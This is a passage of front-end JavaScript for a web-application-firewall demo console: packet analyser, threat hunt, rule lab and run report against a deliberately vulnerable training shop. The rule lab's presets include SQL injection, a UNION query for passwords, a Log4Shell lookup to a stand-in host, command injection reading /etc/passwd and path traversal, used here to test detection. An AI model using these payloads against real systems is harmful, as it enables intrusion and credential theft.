  <div class="banner" style="background-image:url('/img/analyser-patch.jpg');margin-bottom:14px;padding:16px 20px"><div class="grow"><h2 style="font-size:17px">Protocol analyser</h2><p style="font-size:13px">Every request the edge inspected, as packets. HTTP bytes are exactly what the sensor received; Ethernet/IP/TCP framing is reconstructed so the capture opens in Wireshark.</p></div><a class="btn small" id="dl" href="/api/pcap">Export run as pcapng</a><a class="btn small" id="dlf" href="#">Export filtered</a></div>
  <div class="filter"><input id="flt" spellcheck="false" placeholder='Display filter, e.g.  sentinel.verdict == blocked && http.request.uri contains "id="'><button class="btn small" id="clr">Clear</button></div>
  <div class="faint" style="font-size:11.5px;margin:6px 0 12px">Fields: ip.src · ip.dst · http.request.method · http.request.uri · http.user_agent · http.response.code · sentinel.verdict · sentinel.score · sentinel.rule · sentinel.category · sentinel.actor · frame.len — ops == != > < contains matches — join with &amp;&amp; / ||</div>
  <div class="pa">
    <div class="panel list" id="plist"><table class="t"><thead><tr><th>No.</th><th>Time</th><th>Source</th><th>Destination</th><th>Protocol</th><th class="n">Length</th><th>Info</th><th>Sentinel</th></tr></thead><tbody id="rows"></tbody></table></div>
    <div class="lower">
      <div class="panel"><header><h3>Packet details</h3><div class="grow"></div><div class="tabs" id="pkts"></div></header><div class="tree" id="tree"><span class="faint">Select a packet.</span></div></div>
      <div class="panel"><header><h3>Bytes</h3><div class="grow"></div><button class="btn small" id="follow">Follow HTTP stream</button></header><div class="hex" id="hex"></div></div>
    </div>
  </div>`;
  let filt = () => true, shown = [], selSeq = arg ? Number(arg) : null, pktIdx = 3, full = null;
  $('#flt').oninput = () => { try { filt = compileFilter($('#flt').value); $('#flt').className = $('#flt').value ? 'okf' : ''; draw(); } catch { $('#flt').className = 'badf'; } };
  $('#clr').onclick = () => { $('#flt').value = ''; $('#flt').oninput(); };
  $('#dlf').onclick = e => { e.preventDefault(); location.href = '/api/pcap?seqs=' + shown.map(x => x.seq).join(','); };
  $('#rows').onclick = e => { const tr = e.target.closest('tr[data-seq]'); if (tr) select(Number(tr.dataset.seq)); };
  $('#follow').onclick = () => { if (!full) return; $('#hex').innerHTML = `<span style="color:#fda4af">${esc(full.raw)}</span>\n<span style="color:#7dd3fc">${esc(full.resp)}</span>`; };
  async function select(seq) {
    selSeq = seq; pktIdx = 3;
    for (const tr of document.querySelectorAll('#rows tr')) tr.classList.toggle('sel', Number(tr.dataset.seq) === seq);
    const r = await api('/api/event?seq=' + seq);
    if (!r.ok) return;
    full = await r.json();
    detail();
  }
  function detail() {
    const e = full, pk = eventPackets(e), p = pk[pktIdx];
    $('#pkts').innerHTML = ['SYN', 'SYN-ACK', 'ACK', 'Request', 'Response'].map((n, i) => `<button class="${i === pktIdx ? 'on' : ''}" data-i="${i}">${n}</button>`).join('');
    $('#pkts').onclick = ev => { const b = ev.target.closest('button'); if (b) { pktIdx = Number(b.dataset.i); detail(); } };
    const b = p.bytes, v6 = b[12] === 0x86;
    const ipOff = 14, tcpOff = ipOff + (v6 ? 40 : 20);
    const ip = v6 ? [...b.slice(ipOff + 8, ipOff + 24)] : [...b.slice(ipOff + 12, ipOff + 20)];
    const fmtIP = (arr, i) => v6 ? arr.slice(i, i + 16).reduce((s, x, k) => s + (k % 2 ? x.toString(16).padStart(2, '0') : (k ? ':' : '') + x.toString(16).padStart(2, '0')), '') : arr.slice(i, i + 4).join('.');
    const sport = (b[tcpOff] << 8) | b[tcpOff + 1], dport = (b[tcpOff + 2] << 8) | b[tcpOff + 3];
    const flags = b[tcpOff + 13];
    const fl = [['SYN', 2], ['ACK', 16], ['PSH', 8], ['FIN', 1]].filter(([, m]) => flags & m).map(([n]) => n).join(', ');
    const payload = new TextDecoder().decode(b.slice(tcpOff + 20));
    const hdrs = payload.split('\r\n\r\n')[0].split('\r\n');
    $('#tree').innerHTML = `
      <details open><summary>Frame ${e.seq}.${pktIdx + 1}: ${b.length} bytes captured, ${new Date(Math.floor(p.t / 1000)).toISOString()}</summary></details>
      <details><summary>Ethernet II</summary><div class="kv"><b>dst</b> ${[...b.slice(0, 6)].map(x => x.toString(16).padStart(2, '0')).join(':')}  <b>src</b> ${[...b.slice(6, 12)].map(x => x.toString(16).padStart(2, '0')).join(':')}  <b>type</b> ${v6 ? 'IPv6 (0x86dd)' : 'IPv4 (0x0800)'}</div></details>
      <details open><summary>Internet Protocol Version ${v6 ? 6 : 4}, Src: ${fmtIP(ip, 0)}, Dst: ${fmtIP(ip, v6 ? 16 : 4)}</summary><div class="kv"><b>ttl</b> 64  <b>protocol</b> TCP (6)${v6 ? '' : `  <b>checksum</b> 0x${((b[ipOff + 10] << 8) | b[ipOff + 11]).toString(16).padStart(4, '0')}`}</div></details>
      <details open><summary>Transmission Control Protocol, Src Port: ${sport}, Dst Port: ${dport}, Flags: [${fl}]</summary><div class="kv"><b>seq</b> ${new DataView(b.buffer).getUint32(tcpOff + 4)}  <b>ack</b> ${new DataView(b.buffer).getUint32(tcpOff + 8)}  <b>window</b> 64240  <b>payload</b> ${b.length - tcpOff - 20} bytes</div></details>
      ${p.http ? `<details open><summary>Hypertext Transfer Protocol: ${esc(hdrs[0])}</summary>${hdrs.slice(1).map(h => `<div class="kv"><b>${esc(h.split(':')[0])}:</b>${esc(h.slice(h.indexOf(':') + 1))}</div>`).join('')}</details>` : ''}
      ${pktIdx === 3 ? `<details open><summary>Sentinel verdict: ${e.verdict.toUpperCase()} (score ${e.score})</summary><div class="kv"><b>source</b> ${esc(e.src)}  <b>fingerprint</b> ${esc(e.fp)}  <b>actor</b> ${esc(stageOf(e))}</div>${e.reason ? `<div class="kv"><b>brain</b> ${esc(e.reason)}</div>` : ''}${(e.findings || []).map(f => `<div class="kv"><b>rule ${f.id}</b> [${esc(f.cat)}] ${esc(f.msg)} <span class="faint">in ${esc(f.loc)}${f.name ? ' ' + esc(f.name) : ''}</span></div>`).join('')}${e.compromised ? `<div class="kv" style="color:#fda4af">COMPROMISED: ${esc(e.compromised)}</div>` : ''}</details>` : ''}`;
    $('#hex').innerHTML = hexdump(b);
  }
  function draw() {
    shown = S.events.filter(e => { try { return filt(e); } catch { return false; } });
    const t0 = S.run ? S.run.started : 0;
    $('#rows').innerHTML = shown.slice(-800).map(e => `<tr data-seq="${e.seq}" class="${e.seq === selSeq ? 'sel' : ''}"><td class="mono faint">${e.seq}</td><td class="mono">${((e.ts - t0) / 1000).toFixed(3)}</td><td class="mono">${esc(e.src)}</td><td class="mono">${e.src.includes(':') ? SERVER_V6 : SERVER_V4}</td><td>HTTP</td><td class="n mono">${e.len || ''}</td><td class="mono trunc">${esc(e.method)} ${esc(e.path)} → ${e.status}</td><td class="v-${e.verdict}">${e.verdict}</td></tr>`).join('');
  }
  if (selSeq) select(selSeq);
  let lastN = -1;
  return { update() { if (S.events.length !== lastN) { lastN = S.events.length; draw(); } } };
}

// ----- threat hunt -----
function hunt(q) {
  const [filterPart, pipe] = q.split('|').map(s => s.trim());
  const terms = (filterPart || '').match(/-?\w+:"[^"]*"|-?\w+:\S+|"[^"]*"|\S+/g) || [];
  const get = { src: e => e.src, verdict: e => e.verdict, cat: e => (e.cats || []).join(' '), rule: e => (e.rules || []).join(' '), method: e => e.method, path: e => e.path, status: e => String(e.status), ua: e => e.ua, actor: e => stageOf(e), fp: e => e.fp, score: e => String(e.score) };
  const glob = s => new RegExp('^' + s.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$', 'i');
  const preds = terms.map(tm => {
    let neg = tm.startsWith('-'); if (neg) tm = tm.slice(1);
    const m = tm.match(/^(\w+):"?(.*?)"?$/);
    let f;
    if (m && get[m[1]]) { const re = glob(m[2]); f = e => get[m[1]](e).split(' ').some(x => re.test(x)) || re.test(get[m[1]](e)); }
    else { const w = tm.replace(/"/g, '').toLowerCase(); f = e => (e.path + ' ' + e.ua).toLowerCase().includes(w); }
    return neg ? e => !f(e) : f;
  });
  let rows = S.events.filter(e => preds.every(p => p(e)));
  if (pipe) {
    const m = pipe.match(/^(?:count by|top\s+\d*\s*)\s*(\w+)/i) || pipe.match(/^count\s+by\s+(\w+)/i);
    if (m && get[m[1]]) {
      const c = {};
      for (const e of rows) { const k = get[m[1]](e) || '(none)'; c[k] = (c[k] || 0) + 1; }
      return { agg: m[1], rows: Object.entries(c).sort((a, b) => b[1] - a[1]) };
    }
  }
  return { rows };
}
function viewHunt() {
  const v = $('#view');
  const presets = [
    ['Who reached the app while attacking?', '-actor:users verdict:allowed | count by src'],
    ['SQL injection by source', 'cat:sqli | count by src'],
    ['Credential stuffing', 'path:/login status:401 | count by fp'],
    ['Requests the brain dropped', 'verdict:dropped | count by src'],
    ['Probes for secrets', 'path:/.* | count by path'],
    ['Any compromise?', 'compromised'],
    ['Rules that fired', 'verdict:blocked | count by rule'],
  ];
  v.innerHTML = `
  <div class="panel pad">
    <div class="filter"><input id="q" spellcheck="false" value="${esc(presets[0][1])}"><button class="btn primary small" id="run">Hunt</button></div>
    <div class="faint" style="font-size:11.5px;margin-top:6px">field:value with * wildcards (src, verdict, cat, rule, method, path, status, ua, actor, fp, score) · -field:value excludes · free words search path and user agent · <code>| count by field</code></div>
    <div style="display:flex;gap:6px;flex-wrap:wrap;margin-top:10px">${presets.map(([n, q]) => `<button class="btn small" data-q="${esc(q)}">${esc(n)}</button>`).join('')}</div>
  </div>
  <div class="panel" style="margin-top:14px"><header><h3 id="hh">Results</h3></header><div class="scroll" style="max-height:620px" id="res"></div></div>`;
  const run = () => {
    const q = $('#q').value;
    const r = q.trim() === 'compromised' ? { rows: S.events.filter(e => e.compromised) } : hunt(q);
    $('#hh').textContent = r.agg ? `${r.rows.length} groups` : `${r.rows.length} matching requests`;
    $('#res').innerHTML = r.agg
      ? `<table class="t"><thead><tr><th>${esc(r.agg)}</th><th class="n">Requests</th></tr></thead><tbody>${r.rows.map(([k, n]) => `<tr><td class="mono">${esc(k)}</td><td class="n">${n}</td></tr>`).join('')}</tbody></table>`
      : `<table class="t"><thead><tr><th>t</th><th>Source</th><th>Actor</th><th>Request</th><th>Status</th><th>Verdict</th><th>Rules</th></tr></thead><tbody>${r.rows.slice(-500).reverse().map(evRow).join('') || '<tr><td colspan="7" class="empty">No matches.</td></tr>'}</tbody></table>`;
  };
  $('#run').onclick = run;
  $('#q').onkeydown = e => { if (e.key === 'Enter') run(); };
  v.addEventListener('click', e => { const b = e.target.closest('[data-q]'); if (b) { $('#q').value = b.dataset.q; run(); } });
  $('#res').onclick = e => { const tr = e.target.closest('tr[data-seq]'); if (tr) location.hash = '#/analyser/' + tr.dataset.seq; };
  run();
  return { update() {} };
}

// ----- rule lab -----
function viewLab() {
  const v = $('#view');
  const presets = [
    ['SQLi tautology', 'GET', "/api/products?id=1' OR '1'='1", '', ''],
    ['UNION exfiltration', 'GET', '/api/products?id=-1 UNION SELECT username,password FROM users--', '', ''],
    ['Log4Shell header', 'GET', '/', 'User-Agent: ${jndi:ldap://evil/a}', ''],
    ['SSTI', 'GET', '/search?q={{7*7}}', '', ''],
    ['JSON command injection', 'POST', '/api/ping', 'Content-Type: application/json', '{"host":"127.0.0.1; cat /etc/passwd"}'],
    ['Traversal (encoded)', 'GET', '/download?file=..%2f..%2fetc%2fpasswd', '', ''],
    ['Benign search', 'GET', "/search?q=women's shell jacket", '', ''],
    ['Benign JSON login', 'POST', '/login', 'Content-Type: application/json', '{"email":"alex@novagear.shop","password":"correct-horse-battery"}'],
  ];
  v.innerHTML = `
  <div class="banner" style="background-image:url('/img/lab-code.jpg');margin-bottom:14px;padding:16px 20px"><div class="grow"><h2 style="font-size:17px">Rule lab</h2><p style="font-size:13px">Send any request through the same engine that guards the shop, without touching the shop or the event log. Use it to test payloads and to check a benign request is not blocked.</p></div></div>
  <div class="grid g2">
    <div class="panel pad">
      <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:12px">${presets.map((p, i) => `<button class="btn small" data-p="${i}">${esc(p[0])}</button>`).join('')}</div>
      <div style="display:grid;grid-template-columns:110px 1fr;gap:8px"><div class="input plain"><select id="m"><option>GET</option><option>POST</option><option>PUT</option></select></div><div class="input plain"><input id="path" class="mono" value="/api/products?id=1"></div></div>
      <label class="faint" style="font-size:12px;display:block;margin:10px 0 4px">Headers (one per line)</label><textarea class="in mono" id="h" rows="4"></textarea>
      <label class="faint" style="font-size:12px;display:block;margin:10px 0 4px">Body</label><textarea class="in mono" id="b" rows="5"></textarea>
      <button class="btn primary" id="go" style="margin-top:12px">Inspect</button>
    </div>
    <div class="panel"><header><h3>Engine verdict</h3></header><div class="pad" id="out"><span class="faint">Run a request to see every finding, its rule, location and score.</span></div></div>
  </div>`;
  v.addEventListener('click', e => { const b = e.target.closest('[data-p]'); if (!b) return; const p = presets[b.dataset.p]; $('#m').value = p[1]; $('#path').value = p[2]; $('#h').value = p[3]; $('#b').value = p[4]; $('#go').click(); });
  $('#go').onclick = async () => {
    const headers = {};
    for (const line of $('#h').value.split('\n')) { const i = line.indexOf(':'); if (i > 0) headers[line.slice(0, i).trim()] = line.slice(i + 1).trim(); }
    let path = $('#path').value;
    if (!path.startsWith('/')) path = '/' + path;
    path = path.replace(/ /g, '%20').replace(/'/g, '%27').replace(/"/g, '%22').replace(/[{}]/g, c => encodeURIComponent(c));
    const r = await (await api('/api/inspect', { method: $('#m').value, path, headers, body: $('#b').value })).json();
    $('#out').innerHTML = `<div style="display:flex;gap:12px;align-items:center;margin-bottom:12px"><span class="pill ${r.blocked ? 'bad' : 'ok'}" style="font-size:13px;padding:4px 12px">${r.blocked ? 'BLOCK' : 'ALLOW'}</span><span>anomaly score <b>${r.score}</b> (blocks at 5)</span></div>
      <table class="t"><thead><tr><th>Rule</th><th>Category</th><th>Score</th><th>Where</th><th>Message</th></tr></thead><tbody>${(r.findings || []).map(f => `<tr><td class="mono">${f.rule_id}</td><td>${esc(f.category)}</td><td class="n">${f.score}</td><td class="mono">${esc(f.location)}${f.name ? ' ' + esc(f.name) : ''}</td><td>${esc(f.message)}</td></tr>`).join('') || '<tr><td colspan="5" class="faint">No findings.</td></tr>'}</tbody></table>`;
  };
  return { update() {} };
}

function viewEvidence() {
  const v = $('#view');
  v.innerHTML = `
  <div class="grid g2">
    <div class="panel pad">
      <h3 style="margin-top:0">Export this run</h3>
      <p class="muted">The event log is the only source for every number in this console. Download it and recompute anything yourself.</p>
      <div style="display:flex;gap:8px;flex-wrap:wrap"><a class="btn" href="/api/events.jsonl">Event log (JSONL)</a><a class="btn" href="/api/pcap">Packet capture (pcapng)</a><a class="btn" href="#/incidents">Incident reports (PDF)</a></div>
      <div class="kv2" style="margin-top:16px" id="sum"></div>
    </div>
    <div class="panel"><header><h3>Recent runs</h3></header><table class="t"><thead><tr><th>Run</th><th class="n">Events</th><th>Start</th><th>Duration</th><th></th></tr></thead><tbody id="runs"></tbody></table></div>
  </div>
  <div class="panel pad" style="margin-top:14px"><h3 style="margin-top:0">Recompute the headline numbers yourself</h3><pre class="mono" style="margin:0;color:#b6c3d3;white-space:pre-wrap">jq -s 'group_by(.verdict) | map({verdict: .[0].verdict, n: length})' sentinel-${esc(S.run ? S.run.id : 'RUN')}.jsonl
jq -s '[.[] | select(.role=="user" and .verdict!="allowed")] | length' sentinel-${esc(S.run ? S.run.id : 'RUN')}.jsonl   # false positives</pre></div>`;
  api('/api/runs').then(r => r.json()).then(rs => {
    $('#runs').innerHTML = rs.map(r => `<tr><td class="mono">${esc(r.run)}</td><td class="n">${r.n}</td><td class="mono">${new Date(r.start).toISOString().slice(0, 19).replace('T', ' ')}</td><td>${((r.end - r.start) / 1000).toFixed(0)} s</td><td><a href="/api/events.jsonl?run=${encodeURIComponent(r.run)}">jsonl</a> · <a href="/api/pcap?run=${encodeURIComponent(r.run)}">pcapng</a></td></tr>`).join('');
  });
  return { update() { const m = metrics(); $('#sum').innerHTML = `<div>Events</div><div>${fmt(m.total)}</div><div>Allowed</div><div>${fmt(m.allowed)}</div><div>Blocked inline</div><div>${fmt(m.blocked)}</div><div>Dropped by brain</div><div>${fmt(m.dropped)}</div><div>Challenged</div><div>${fmt(m.challenged)}</div><div>Brain actions</div><div>${S.actions.length}</div><div>Alerts</div><div>${S.alerts.length}</div>`; } };
}

function viewDownloads() {
  const v = $('#view');
  v.innerHTML = `
  <div class="grid" style="grid-template-columns:repeat(3,minmax(0,1fr))">
    <div class="tier-card"><span class="pill mute" style="align-self:flex-start">Free</span><h3>Community</h3><ul><li>Sentinel sensor binary (Windows, Linux, macOS)</li><li>sentinel-report evidence &amp; report CLI</li><li>Demo console access</li></ul><button class="btn" data-tier="free">Request Free</button></div>
    <div class="tier-card hl"><span class="pill info" style="align-self:flex-start">Pro</span><h3>Pro</h3><ul><li>Everything in Free</li><li>sentinel-capture packet agent (Npcap / libpcap)</li><li>Rule packs and threat-intel feeds</li><li>Your own console account and Telegram alerts</li></ul><button class="btn primary" data-tier="pro">Request Pro</button></div>
    <div class="tier-card"><span class="pill warn" style="align-self:flex-start">Enterprise</span><h3>Enterprise</h3><ul><li>Several protected sites</li><li>Custom rules and playbooks</li><li>Onboarding help</li></ul><button class="btn" data-tier="enterprise">Talk to us</button></div>
  </div>
  <div class="panel" style="margin-top:16px"><header><h3>Your access</h3></header><div class="pad kv2"><div>Account</div><div>${esc(S.me.user)}</div><div>Plan</div><div>${esc(S.me.tier)}</div><div>Downloads</div><div>${S.me.tier === 'pro' || S.me.tier === 'enterprise' ? 'Pro downloads are sent by the administrator after approval.' : 'Free downloads only. Request Pro above; requests are approved by the administrator.'}</div></div></div>`;
  v.addEventListener('click', e => { const b = e.target.closest('[data-tier]'); if (b) location.href = '/request.html?tier=' + b.dataset.tier; });
  return { update() {} };
}

function viewAbout() {
  $('#view').innerHTML = `<div class="panel pad" style="max-width:920px;line-height:1.65">
  <h2 style="margin-top:0">What is real in this demo</h2>
  <p><b>Real:</b> the detection engine is Sentinel's Go code compiled to WebAssembly, running in a Cloudflare Worker. The NovaGear shop is a <b>separate</b> Worker with no public address; Sentinel reaches it over a private service binding. Every request to <code>/shop</code>, from the attack lab or from your own <code>curl</code>, is inspected by the engine and judged by the brain (also Go), and the brain's blocks, challenges and account protections change what happens to the next request. Every count is computed from the event log, which you can download.</p>
  <p><b>How we know an attack worked:</b> the shop is a genuinely vulnerable training target. The headline attacks really execute, but only against throwaway, fake-data structures: SQL injection on a real SQLite database, command injection on a small shell emulator, path traversal on an in-memory filesystem. The shop reports each successful exploit to the edge, and that is the ground truth behind <span class="pill bad">BREACHED</span>. Run an attack with protection <b>OFF</b> to see it.</p>
  <p><b>Simulated, and why:</b> a browser has one IP address and cannot set a User-Agent, so the attack lab names the source address (only RFC 5737 / RFC 2544 test ranges) and the tool's user agent in headers the edge accepts only with this run's token. Packet framing below HTTP is reconstructed around the real HTTP bytes. Telegram delivery is real once a bot token is configured.</p>
  <p><b>Two layers at the edge:</b> Cloudflare's managed rules sit in front of the Worker and answer some famous payloads (Log4Shell, Shellshock) before Sentinel sees them; the lab counts those separately.</p>
  <p><b>Known gaps, shown openly:</b> there is no open-redirect signature yet, so that attack can succeed even with protection ON.</p>
  <h3>The ${ATTACKS.length} attacks</h3><table class="t"><thead><tr><th>Attack</th><th>Tool</th><th>OWASP</th><th>ATT&amp;CK</th><th>Target</th></tr></thead><tbody>${ATTACKS.map(a => `<tr><td><b>${esc(a.name)}</b></td><td>${esc(a.tool)}</td><td>${esc(a.owasp)}</td><td class="mono">${esc(a.attack)}</td><td class="mono">${esc(a.target)}</td></tr>`).join('')}</tbody></table>
  <p class="credit" style="margin-top:14px">Background photos via Unsplash (Unsplash License), colour-graded for this console.</p></div>`;
  return { update() {} };
}

// ----- printable run report (the PDF is this page, printed) -----
function viewReport() {
  const v = $('#view');
  return {
    update() {
      const m = metrics();
      if (!S.run) return;
      const first = S.events[0], last = S.events[S.events.length - 1];
      const dur = first && last ? ((last.ts - first.ts) / 1000).toFixed(0) : 0;
      const acts = S.actions.filter(a => a.kind !== 'expired');
      const blk = acts.find(a => a.kind === 'block-ip');
      const order = [...ATTACKS.map(a => a.id).filter(id => m.stages[id]), ...Object.keys(m.stages).filter(id => !attackById(id) && id !== 'users'), 'users'].filter(id => m.stages[id]);
      const rows = order.map(id => {
        const g = m.stages[id];
        const a = attackById(id);
        return `<tr><td><b>${esc(attackName(id))}</b><div class="faint" style="font-size:11.5px">${esc(a ? a.tool + ' · ' + a.attack : id === 'users' ? 'Chrome, Firefox, Safari' : '')}</div></td><td style="font-size:12px">${esc(a ? a.desc : id === 'users' ? 'Eight sessions browsing, searching, reviewing and signing in' : 'Requests sent by hand')}</td><td class="n">${g.sent}</td><td class="n">${g.blocked}</td><td class="n">${g.dropped}</td><td class="n">${g.challenged}</td><td class="n">${g.allowed}</td><td class="n">${g.compromised}</td></tr>`;
      }).join('');
      const tl = [];
      for (const a of acts) tl.push([a.ts, `<span class="pill ${a.tier.toLowerCase()}">${a.tier}</span> <b>${esc(a.kind)}</b> <span class="mono">${esc(a.target)}</span>${a.confidence ? ` · confidence <b>${a.confidence.toFixed(3)}</b>` : ''} — ${esc(a.reason)}`]);
      for (const al of S.alerts) tl.push([al.ts + 0.5, `<span class="faint">alert delivered to SOC head:</span> ${esc(al.title)}`]);
      for (const id of order.filter(x => x !== 'users')) {
        const e = S.events.find(x => stageOf(x) === id);
        if (e) tl.push([e.ts - 0.5, `<b>${esc(attackName(id))}</b> begins from <span class="mono">${esc(e.src)}</span>: <span class="mono">${esc(e.method + ' ' + e.path.slice(0, 70))}</span> → ${e.verdict}`]);
      }
      tl.sort((a, b) => a[0] - b[0]);
      v.innerHTML = `
      <div class="noprint" style="display:flex;gap:8px;margin-bottom:14px"><div style="flex:1" class="muted">Generated from the live event log of the current run. Print it to save the PDF.</div><button class="btn small primary" onclick="print()">Save as PDF</button></div>
      <div class="panel pad">
        <div class="faint mono">SENTINEL · LIVE ATTACK REPORT · RUN ${esc(S.run.id)} · ${new Date(S.run.started).toISOString().slice(0, 16).replace('T', ' ')} UTC</div>
        <h1 style="margin:8px 0 6px;font-size:26px">${order.length - 1} attacks against NovaGear with protection ${S.run.mode === 'monitor' ? 'OFF' : 'ON'}: ${m.compromised ? m.compromised + ' requests breached the shop' : 'no attack breached the shop'}</h1>
        <p style="margin:0">Over ${dur} seconds the demo shop received <b>${fmt(m.total)}</b> requests: <b>${fmt(m.attack)}</b> from attackers and <b>${fmt(m.users)}</b> from real users. Sentinel stopped <b>${fmt(m.stopped)}</b> attack requests (${pct(m.stopped, m.attack)}): ${fmt(m.blocked)} blocked by signatures, ${fmt(m.dropped)} dropped and ${fmt(m.challenged)} challenged because of brain decisions. ${fmt(m.attackReached)} attack requests reached the application and <b>${fmt(m.compromised)}</b> compromised it. <b>${fmt(m.usersBlocked)}</b> of ${fmt(m.users)} real-user requests were blocked. The brain made ${acts.length} decisions${blk ? `; its first block came ${((blk.ts - S.run.started) / 1000).toFixed(1)} s into the run` : ''}, and ${S.alerts.length} alerts reached the SOC head.</p>
      </div>
      <div class="grid g6" style="margin-top:14px">${kpis(m)}</div>
      <div class="panel" style="margin-top:14px"><header><h3>1 · Traffic by verdict, with brain decisions</h3></header><div class="pad">${trafficChart(S.events, S.actions)}${legend}</div></div>
      <div class="panel" style="margin-top:14px"><header><h3>2 · What the attacker did and what happened to it</h3></header><table class="t"><thead><tr><th>Attack</th><th>What it does</th><th class="n">Total</th><th class="n">Blocked inline</th><th class="n">Dropped (brain)</th><th class="n">Challenged (brain)</th><th class="n">Reached app</th><th class="n">Compromised</th></tr></thead><tbody>${rows}</tbody></table><div class="pad faint" style="font-size:11.5px">Requests that Cloudflare's own managed rules answered before they reached Sentinel are not in this table; the event log never sees them.</div></div>
      <div class="panel" style="margin-top:14px"><header><h3>3 · Timeline</h3></header><table class="t"><tbody>${tl.map(([ts, h]) => `<tr><td class="mono faint" style="white-space:nowrap">+${((ts - S.run.started) / 1000).toFixed(1)} s</td><td>${h}</td></tr>`).join('')}</tbody></table></div>
      <div class="panel" style="margin-top:14px"><header><h3>4 · How the brain decided</h3></header><div class="pad">
        <p style="margin-top:0">Confidence = 1 − Π(1 − pᵢ) over the evidence seen in the last 60 s. The brain blocks a source at 0.90 or more, challenges at 0.70, watchlists at 0.40, and never applies a block wider than one address without a human.</p>
        ${acts.filter(a => a.evidence && a.evidence.length).map(a => `<div style="padding:8px 0;border-top:1px solid var(--line)"><b>${esc(a.kind)}</b> <span class="mono">${esc(a.target)}</span> · ${a.tier} · confidence ${a.confidence.toFixed(3)} · ${esc(a.incident)}${a.evidence.map(x => `<div class="mathline">• ${esc(x)}</div>`).join('')}</div>`).join('')}
      </div></div>
      <div class="panel" style="margin-top:14px"><header><h3>5 · Notifications received by the SOC head</h3></header><div class="alerts" style="max-height:none">${S.alerts.map(a => alertHTML(a, false)).join('')}</div></div>
      <div class="panel" style="margin-top:14px"><header><h3>6 · Incidents</h3></header><table class="t"><thead><tr><th>ID</th><th>Title</th><th>Tier</th><th>Status</th><th>Confidence</th><th class="n">Sources</th><th class="n">Actions</th></tr></thead><tbody>${(S.brain.incidents || []).map(i => `<tr><td class="mono">${i.id}</td><td>${esc(i.title)}</td><td>${i.tier}</td><td>${i.status}</td><td class="mono">${i.confidence.toFixed(3)}</td><td class="n">${i.sources.length}</td><td class="n">${i.actions.length}</td></tr>`).join('')}</tbody></table></div>
      <div class="panel pad" style="margin-top:14px"><h3 style="margin-top:0">7 · Method and limits</h3>
        <p style="margin:0 0 8px">Engine and brain: Sentinel's Go code compiled to WebAssembly, running in a Cloudflare Worker in front of the demo shop. Every request above is a real HTTP request; every number is counted from the run's event log, downloadable as JSONL and pcapng from the console.</p>
        <p style="margin:0">Simulated: source addresses (RFC 5737 / RFC 2544 test ranges, sent in a header the edge honours only with this run's token) and tool user agents, because a browser has one IP and cannot set User-Agent. Packet framing below HTTP is reconstructed. Timing is real, so repeated runs differ slightly.</p></div>`;
    },
  };
}

start();
